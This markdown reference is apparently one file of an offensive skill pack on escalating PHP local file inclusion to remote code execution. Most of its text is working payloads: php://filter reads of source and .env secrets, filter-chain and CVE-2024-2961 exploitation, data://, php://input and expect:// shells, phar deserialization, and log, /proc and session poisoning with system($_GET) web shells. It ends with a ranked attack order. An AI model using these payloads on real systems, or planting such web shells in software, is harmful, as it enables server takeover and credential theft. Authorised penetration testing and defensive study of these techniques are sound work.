# PHP Wrappers & LFI → RCE

PHP's stream wrappers turn file inclusion from "read a file" into a Swiss-army knife:
read source without executing it, inject code inline, trigger deserialization, and —
with filter chains — *synthesize* arbitrary PHP in memory. This file is the escalation
engine of the skill. Use scoped commands (`id`, `hostname`) and your own infrastructure.

Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal. `allow_url_include` and
`allow_url_fopen` are the two ini switches that gate URL-based wrappers.

---

## Wrapper reachability at a glance

| Wrapper | Needs `allow_url_include` | Read | Execute (RCE) |
|---|---|---|---|
| `php://filter` | No ★ | ✅ (base64 source) | ✅ via filter chain (§G1) |
| `php://input` | Yes | — | ✅ POST body |
| `data://` | Yes | ✅ | ✅ inline code |
| `expect://` | No (needs `expect` ext) | — | ✅ direct command |
| `zip://` / `phar://` | No | ✅ | ✅ (phar=deserialize) |
| `file://` / `compress.*` / `glob://` | No | ✅ | — |
| `http(s)://` / `ftp://` | Yes | ✅ (fetch) | ✅ (RFI) |
| `ssh2://` | No (needs `ssh2` ext) | ✅ | ✅ (`ssh2.exec`) |

First question on any PHP LFI: **is the sink `include`/`require` (executes) or
`readfile`/`file_get_contents` (reads)?** Reads → go for source/secrets + the blind
oracle + CVE-2024-2961. Executes → every RCE primitive below is in play.

---

## 1. `php://filter` — read source without executing it ★

An `include()` of `config.php` *runs* it (you get nothing). Wrap it to base64 so PHP
hands you the bytes instead:

```
php://filter/convert.base64-encode/resource=config.php
php://filter/read=convert.base64-encode/resource=/var/www/html/.env
php://filter/convert.base64-encode/resource=file:///etc/passwd
```
Decode the response → full source, DB creds, `APP_KEY`, API keys. **The single most
useful LFI move.** Chain filters for odd charsets/binaries:
```
php://filter/convert.iconv.UTF-8.UTF-16LE|convert.base64-encode/resource=/path
php://filter/zlib.inflate/resource=/path.gz        (for compressed logs/backups)
```
⚑ A forced appended extension is harmless here — the stream ignores anything after the
`resource=` target it resolves (`04` §5).

## 2. `php://filter` filter-chain → RCE (no file write, `allow_url_include=off`) ★

Chaining `convert.iconv.*` and `convert.base64-*` filters can **emit arbitrary bytes**:
base64-decode silently drops out-of-alphabet chars, UTF-7/UTF-16/ISO-2022-KR conversions
*prepend* known bytes, and iconv table-hops let you place any character at the front of
the stream. Iterating this builds a chosen PHP string in memory, which the `include`
then executes — **with the default `allow_url_include=off` and no writable file**, since
the resource can be `php://temp`.

Generate the chain with Synacktiv's tool:
```bash
python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;?>'
# → paste the emitted convert.iconv|...|convert.base64-decode chain:
?page=php://filter/convert.iconv.UTF8.CSISO2022KR|…|convert.base64-decode/resource=php://temp&0=id
```
⚑ Chains are long (often 10–14 KB). Apache's default 8 KB header limit can truncate a
chain sent in a header; nginx's 16 KB default usually passes. Prefer the body/a param.
⚑ PHP's `filter.max_filter_count` RFC (long-chain deprecation/limit) mitigates this on
patched builds — a very long chain may be rejected.
[Synacktiv: PHP filter chains](https://synacktiv.com/publications/php-filters-chain-what-is-it-and-how-to-use-it) ·
[RFC: limit filter chains](https://wiki.php.net/rfc/limit-maximum-number-of-filter-chains).

## 3. CVE-2024-2961 — iconv glibc OOB write → RCE from a *read* primitive ★

Charles Fol's 2024 bug: glibc's `iconv`, converting to **ISO-2022-CN-EXT**, skips an
output-bound check and writes 1–3 bytes past the buffer. PHP reaches it through
`convert.iconv.UTF-8.ISO-2022-CN-EXT` in `php://filter`, so **any file-read sink**
(`file_get_contents`, `readfile`, `include`, a `php://filter` reach) that can be steered
through that filter is exploitable — not just inclusion.

The public `cnext` exploit:
1. Reads `/proc/self/maps` (via a filter chain) to locate the PHP heap + libc filename,
   then resolves `system()`.
2. Uses `zlib.inflate` + the undocumented `dechunk` filter to create/resize many heap
   buckets and groom the allocator.
3. Fires the iconv overflow to corrupt a free-list pointer → write-what-where.
4. Overwrites `zend_mm_heap`'s custom-heap `_free` pointer with `system()` and sets
   `use_custom_heap`, so the next free runs your command.

Works **PHP 7.0.0–8.3.7** without per-target tuning, exploit < 1 KB, on hosts with
vulnerable glibc (≤ 2.39, fixed 2.40 / 2.39-31). The separate `wrapwrap` tool disguises
`/proc/self/maps` and libc as GIFs to pass `getimagesize()`-style checks (§H6 in `03`).
```
# trigger charset inside the chain:
convert.iconv.UTF-8.ISO-2022-CN-EXT
# full weaponized chain + heap grooming: ambionics/cnext-exploits
```
[Lexfo: Iconv, set the charset to RCE (part 1)](https://blog.lexfo.fr/iconv-cve-2024-2961-p1.html) ·
[ambionics/cnext-exploits](https://github.com/ambionics/cnext-exploits) ·
[Red Hat CVE-2024-2961](https://access.redhat.com/security/cve/CVE-2024-2961).

## 4. `php://input` — execute the POST body (needs `allow_url_include=On`)

```
?page=php://input
POST body:  <?php system($_GET['c']); ?>
            ?c=id      (append to URL)
```
When the include target is `php://input`, PHP interprets the request body as PHP.

## 5. `data://` — inline code (needs `allow_url_include=On`)

```
?page=data://text/plain,<?php system($_GET['c']);?>&c=id
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id
```
Base64 avoids quoting/filters. For a *read* proof (no exec): `data://text/plain,HELLO`.

## 6. `expect://` — direct command (needs `expect` PECL ext)

```
?page=expect://id
```
Instant RCE where loaded; rare in the wild.

## 7. `zip://` and `phar://`

**`zip://` — include code from an uploaded archive:**
```bash
echo '<?php system($_GET["c"]); ?>' > p.php && zip a.zip p.php
?page=zip:///var/www/uploads/a.zip%23p.php&c=id          (# = %23)
```

**`phar://` — deserialization → RCE ★:** touching a `phar://` with almost any file op
(`include`, `file_exists`, `getimagesize`, `is_file`) unserializes the Phar's metadata,
instantiating PHP objects → POP gadget chain:
```bash
phpggc -p phar -o evil.phar Monolog/RCE1 system id     # build a phar with a gadget
mv evil.phar evil.jpg
?page=phar:///var/www/uploads/evil.jpg/x
```
Needs a reachable gadget chain (framework autoload). Cross-ref the `deserialization`
skill. ⚑ Works even when the sink only *stats* the file, not just on include.

## 8. Log poisoning (write-then-include) ★

Inject PHP into a log the LFI can read, then include the log. Pick a log that (a)
records a field you control and (b) is readable by the web user.

```
# Apache/nginx access log — User-Agent is logged verbatim:
curl http://t/ -A '<?php system($_GET["c"]);?>'
?page=/var/log/apache2/access.log&c=id
# common paths: /var/log/nginx/access.log  /var/log/httpd/access_log  /var/log/apache2/error.log
```
Other poisonable logs:
- **error.log** — send a request whose path/param *is* the PHP payload; PHP/Apache logs it.
- **SSH `auth.log`/`secure`** — `ssh '<?php system($_GET["c"]);?>'@target`; username is logged.
- **mail** (`/var/log/mail.log`) — PHP in SMTP `MAIL FROM`.
- **FTP** (`/var/log/vsftpd.log`) — PHP as the FTP username.
⚑ Logs are often large → the include may be slow; grep output and keep payloads short.
⚑ Modern distros frequently make logs root-only readable — then prefer §9/§10 or the
filter chain.

## 9. `/proc` inclusion

- **`/proc/self/environ`** — contains `HTTP_USER_AGENT`; poison it, then include:
  ```
  curl 'http://t/?page=/proc/self/environ&c=id' -A '<?php system($_GET["c"]);?>'
  ```
  ⚑ Readable only if the web user owns the process (older setups; often restricted now).
- **`/proc/self/fd/N`** — include an open file descriptor (a log FD, or a temp file from
  your own slow upload held open). Brute `N` from 0 upward:
  ```
  ?page=/proc/self/fd/7
  ```
- **`/proc/self/cmdline`, `/proc/self/status`, `/proc/self/maps`** — recon (and maps is
  the CVE-2024-2961 leak source).

## 10. PHP session poisoning ★

Write PHP into *your own* session file, then include it.
- **Via a stored session var:** find a value the app saves into `$_SESSION` (username,
  prefs, last-search). Set it to `<?php system($_GET["c"]);?>`, then:
  ```
  ?page=/var/lib/php/sessions/sess_‹YOUR-PHPSESSID›&c=id
  # also: /tmp/sess_*  /var/lib/php5/sess_*  (session.save_path)
  ```
- **Via `PHP_SESSION_UPLOAD_PROGRESS`** (★, no app-side session write needed): with
  `session.upload_progress.enabled=On` (default), a multipart upload containing a form
  field named `PHP_SESSION_UPLOAD_PROGRESS` writes its value into the session file.
  ```
  # multipart POST with Cookie: PHPSESSID=x
  #   name="PHP_SESSION_UPLOAD_PROGRESS"  value="<?php system($_GET['c']);?>"
  ?page=/var/lib/php/sessions/sess_x&c=id
  ```
  ⚑ The progress entry is cleared when the upload finishes — race it, or send a slow/
  chunked upload so the session file still holds your payload at include time.

## 11. phpinfo() + upload race

If a reachable page calls `phpinfo()`, it leaks the per-request temp-upload path
(`[tmp_name] => /tmp/phpXXXXXX`). Flood multipart uploads to that endpoint, parse the
tmp path from the response, and include it *before* PHP deletes it on request end. A
scripted race (many parallel uploads + includes) wins reliably. Classic fallback when no
persistent write primitive exists.

---

## Decision order for LFI → RCE

```
1. php://filter base64  → read source/.env/config  (always do this first — free intel)
2. Execute sink?  → filter-chain→RCE (G1/§2)      — no write, default ini, start here
3. Vulnerable glibc + any file-read?  → CVE-2024-2961 (§3)
4. Can host a file + allow_url_include=On?  → data:// (§5) / php://input (§4) / RFI (06)
5. Readable, poisonable log?  → log poisoning (§8)
6. /proc readable?  → environ/fd (§9)
7. Session dir readable?  → session poisoning / upload-progress (§10)
8. phpinfo reachable?  → upload race (§11)
9. Can upload an archive + gadget chain?  → phar:// deserialize (§7)
10. Blind (no reflection)?  → error-based filter oracle (08 / 03 §H5)
```

> `expect://`/`ssh2://` need PECL extensions (check a leaked `phpinfo`/`.env`). Next:
> `06-rfi-and-remote-wrappers.md` for remote inclusion, then `07` for target files.
